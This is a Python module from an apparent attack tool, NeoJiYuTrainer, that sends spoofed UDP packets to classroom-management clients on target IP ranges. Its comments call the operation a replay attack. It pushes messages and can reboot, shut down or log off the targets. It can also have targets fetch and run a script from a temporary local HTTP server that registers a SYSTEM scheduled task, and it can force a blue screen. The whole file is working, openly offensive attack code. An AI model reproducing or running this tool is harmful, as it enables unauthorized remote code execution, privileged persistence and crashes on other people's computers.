# SPDX-License-Identifier: MIT
"""发送参数校验、报文组装与结果汇总。"""

from math import isfinite

from NeoJiYuTrainer.Features.Scan import Service as scan_service
from NeoJiYuTrainer.Features.Send.Data import DEVICE_ACTION_CODES
from NeoJiYuTrainer.Packets.BlueScreen import blue_screen_packets
from NeoJiYuTrainer.Packets.Codec import pkg_sendlist, split_message
from NeoJiYuTrainer.Packets.Constants import LOGOFF_COMMAND, basicCMD
from NeoJiYuTrainer.Packets.Elevated import elevated_packets
from NeoJiYuTrainer.Shared.Logs import Runtime as runtime
from NeoJiYuTrainer.System.Net.Targets import count_targets, get_ip
from NeoJiYuTrainer.System.Net.Udp import send_tracked


def validate_options(options):
    """校验发送参数，不合法时抛出带中文提示的 ValueError。"""
    if not options.target.strip():
        raise ValueError("请填写目标地址")
    try:
        count_targets(options.target.strip())
    except ValueError as error:
        raise ValueError("目标地址格式无效") from error
    if not 1 <= options.port <= 65535:
        raise ValueError("端口必须在 1 到 65535 之间")
    if options.loops < 1:
        raise ValueError("发送轮数必须大于 0")
    if options.interval < 0 or not isfinite(options.interval):
        raise ValueError("发送间隔必须是有限的非负数")
    if options.message and not str(options.message).strip():
        raise ValueError("消息不能为空")
    if options.command and not str(options.command).strip():
        raise ValueError("命令不能为空")
    if options.extra and options.extra not in DEVICE_ACTION_CODES:
        raise ValueError("网络发送仅支持 r、s、l 或 b 扩展操作")
    if not options.message and not options.command and not options.extra:
        raise ValueError("至少填写消息、命令或选择设备操作")


def prepare_packets(options, report=None):
    """按发送参数组装报文列表，消息超长时拆成多个报文。

    Args:
        options: 发送参数。
        report: 进度回调，接收中文状态文本。

    Returns:
        list[list[int]]: 待发送报文。
    """
    validate_options(options)
    packets = []
    if options.message:
        for chunk in split_message(options.message):
            if options.cancel_event and options.cancel_event.is_set():
                raise RuntimeError("操作已取消")
            packets.append(pkg_sendlist("-msg", chunk))
    if options.command:
        # 命令正文塞进报文会超长，改由本机临时 HTTP 托管脚本，
        # 报文只负责取回并执行，脚本自己注册 SYSTEM 计划任务。
        packets.extend(elevated_packets(options.target, options.command))
    if options.extra in {"r", "s"}:
        packets.append(basicCMD["-" + options.extra].copy())
    elif options.extra == "l":
        packets.append(pkg_sendlist("-c", LOGOFF_COMMAND))
    elif options.extra == "b":
        # 蓝屏脚本由本机临时 HTTP 托管，只发一条让目标取回执行的命令。
        packets.extend(blue_screen_packets(options.target))
    if report:
        report("已准备 %d 条报文" % len(packets))
    return packets


def execute_send_report(options, report=None):
    """按发送参数发送报文，并汇总每个目标的送达判定。

    Args:
        options: 发送参数。
        report: 进度回调，接收中文状态文本。

    Returns:
        SendOutcome: 发送总数与每个目标的送达判定。
    """
    validate_options(options)
    emit = report or (lambda message: None)
    raw_targets = get_ip(options.target.strip())
    targets, scanned = scan_service.resolve_online_targets(
        options.target,
        raw_targets,
        emit=emit,
        cancel=options.cancel_event,
        category="重放攻击",
    )
    if options.cancel_event and options.cancel_event.is_set():
        raise RuntimeError("操作已取消")
    packets = prepare_packets(options, emit)
    runtime.debug(
        "重放攻击",
        "发送任务已准备",
        "目标：%s；目标数：%d；报文数：%d；端口：%d；轮数：%d；间隔：%.3g 秒"
        % (
            options.target,
            len(targets),
            len(packets),
            options.port,
            options.loops,
            options.interval,
        ),
    )
    emit("目标数量：%d，报文数量：%d" % (len(targets), len(packets)))
    send_options = {"hosts": targets} if scanned else {}
    outcome = send_tracked(
        packets,
        options.target,
        options.port,
        options.loops,
        options.interval,
        emit,
        options.cancel_event,
        **send_options,
    )
    failed = outcome.failed
    runtime.debug(
        "重放攻击",
        "发送结果汇总",
        "已发送报文：%d；目标数：%d；失败目标：%d"
        % (outcome.sent, len(outcome.deliveries), len(failed)),
    )
    if failed:
        emit(
            "本机发送完成，共 %d 个报文；%d/%d 个目标失败：%s"
            % (
                outcome.sent,
                len(failed),
                len(outcome.deliveries),
                "；".join("%s %s" % (item.host, item.state.text) for item in failed),
            )
        )
    else:
        emit(
            "本机发送完成，共 %d 个报文；%d 个目标均未发现异常"
            % (outcome.sent, len(outcome.deliveries))
        )
    return outcome


def execute_send(options, report=None):
    """按发送参数组装并发送报文，返回发送的报文数量。"""
    return execute_send_report(options, report).sent
